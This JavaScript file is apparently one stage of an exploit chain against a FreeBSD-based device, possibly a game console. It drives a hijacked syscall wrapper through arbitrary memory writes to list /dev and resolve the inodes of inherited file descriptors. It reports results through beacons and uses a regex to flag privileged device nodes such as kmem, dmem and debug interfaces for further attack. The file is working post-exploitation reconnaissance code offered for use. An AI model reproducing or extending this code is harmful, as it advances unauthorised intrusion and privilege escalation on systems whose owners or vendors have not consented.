// cap-62 BORROW probe, stage 3 — name inherited char-device fds by reading /dev directly
//
// Stage 2 could not name fd0/1/2 (ino 18/19/42) or fd7 (ino 4) because device-name guesses
// mostly ENOENT and the syscall wrapper collapses every errno to -1 (EPERM vs ENOENT
// indistinguishable). This probe sidesteps guessing: open("/dev") + getdents() returns every
// devfs node's name AND d_fileno (same inode namespace as st_ino), so we build a complete
// fileno->name map and look up the inherited fds' inodes (4,18,19,42) exactly.
//
// NON-DESTRUCTIVE: open(O_RDONLY) + getdents reads only. Cannot panic.
// Swap over payload.js. Fallback: fd_resolve.js, fd_inventory.js.

const SYS_OPEN = 0x5;
const SYS_GETDENTS = 0x110;
// O_RDONLY = 0.

const NBUF = 8;          // getdents calls; each continues the dir offset of the last
const BUFSZ = 0x1000;    // 4 KB per call -> 32 KB total (reports per-call bytes so truncation is visible)

// struct dirent (FreeBSD pre-ino64): d_fileno u32 @0, d_reclen u16 @4, d_type u8 @6,
// d_namlen u8 @7, d_name @8.
const TARGET_INOS = { 4: 'fd7(0644)', 18: 'fd1', 19: 'fd2', 42: 'fd0' };

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let ls = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const calls = [];

  const p = '/dev';
  const path = malloc(p.length + 1);
  for (let i = 0; i < p.length; i++) write8(path + i, p.charCodeAt(i));
  write8(path + p.length, 0);

  // open("/dev", O_RDONLY) -> fd forwarded into every getdents call.
  const op = poc_syscall(SYS_OPEN, [path, 0, 0]);
  op.socket = true; // reuse fd-forwarding: store rax into later {fd:true} arg0 immediates
  calls.push(op);

  const buf_off = new Array(NBUF);
  for (let j = 0; j < NBUF; j++) {
    const buf = malloc(BUFSZ);
    for (let k = 0; k < BUFSZ; k += 8) write64(buf + k, 0);
    buf_off[j] = buf - backing;
    const gd = poc_syscall(SYS_GETDENTS, [0, buf, BUFSZ]);
    gd.fd = true;
    calls.push(gd);
  }

  // slots: 0 getpid, 1 open, 2..(1+NBUF) getdents.
  ls = { open_slot: 1, gd_slot0: 2, buf_off };
  return calls;
}

function poc_main() {
  if (!ls) { beacon('DEVLS', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u8 = (o) => stage_view.getUint8(o);
  const u16 = (o) => stage_view.getUint16(o, true);
  const u32 = (o) => stage_view.getUint32(o, true) >>> 0;

  const fd = slot(ls.open_slot);
  beacon('DEVLS', `open(/dev)=${fd}`);
  flush_beacons();
  if (fd < 0) { beacon('DEVLS', 'cannot open /dev — fallback needed'); flush_beacons(); return; }

  const name2 = {};     // fileno -> name
  let total = 0, nodes = 0;
  for (let j = 0; j < NBUF; j++) {
    const n = slot(ls.gd_slot0 + j);
    beacon('GD', `call${j} bytes=${n}`);
    if (n <= 0) continue;
    total += n;
    const base = ls.buf_off[j];
    let off = 0;
    while (off + 8 <= n) {
      const fileno = u32(base + off);
      const reclen = u16(base + off + 4);
      const namlen = u8(base + off + 7);
      if (reclen === 0) break;
      let nm = '';
      for (let k = 0; k < namlen && off + 8 + k < n; k++) nm += String.fromCharCode(u8(base + off + 8 + k));
      if (nm) { name2[fileno] = nm; nodes++; }
      off += reclen;
    }
  }
  flush_beacons();
  beacon('DEVLS', `nodes=${nodes} bytes=${total} (if a getdents call hit ${BUFSZ} the dir may be truncated)`);
  flush_beacons();

  // Resolve the inherited fds' inodes against the real /dev listing.
  for (const ino in TARGET_INOS) {
    const nm = name2[ino] || '<not-in-/dev>';
    beacon('RESOLVE', `${TARGET_INOS[ino]} ino=${ino} => /dev/${nm}`);
  }
  flush_beacons();

  // Also dump every node whose name hints at privilege, for context.
  const hot = [];
  for (const ino in name2) {
    const nm = name2[ino];
    if (/deci|dbg|icc|sbl|sc_|cloud|sdma|fw|pup|mdbg|auth|priv|dmem|vnode|kmem|mem|dipsw|console|klog/i.test(nm))
      hot.push(`${nm}:ino${ino}`);
  }
  beacon('DEVLS_HOT', `[${hot.join(' ')}]`);
  flush_beacons();
}
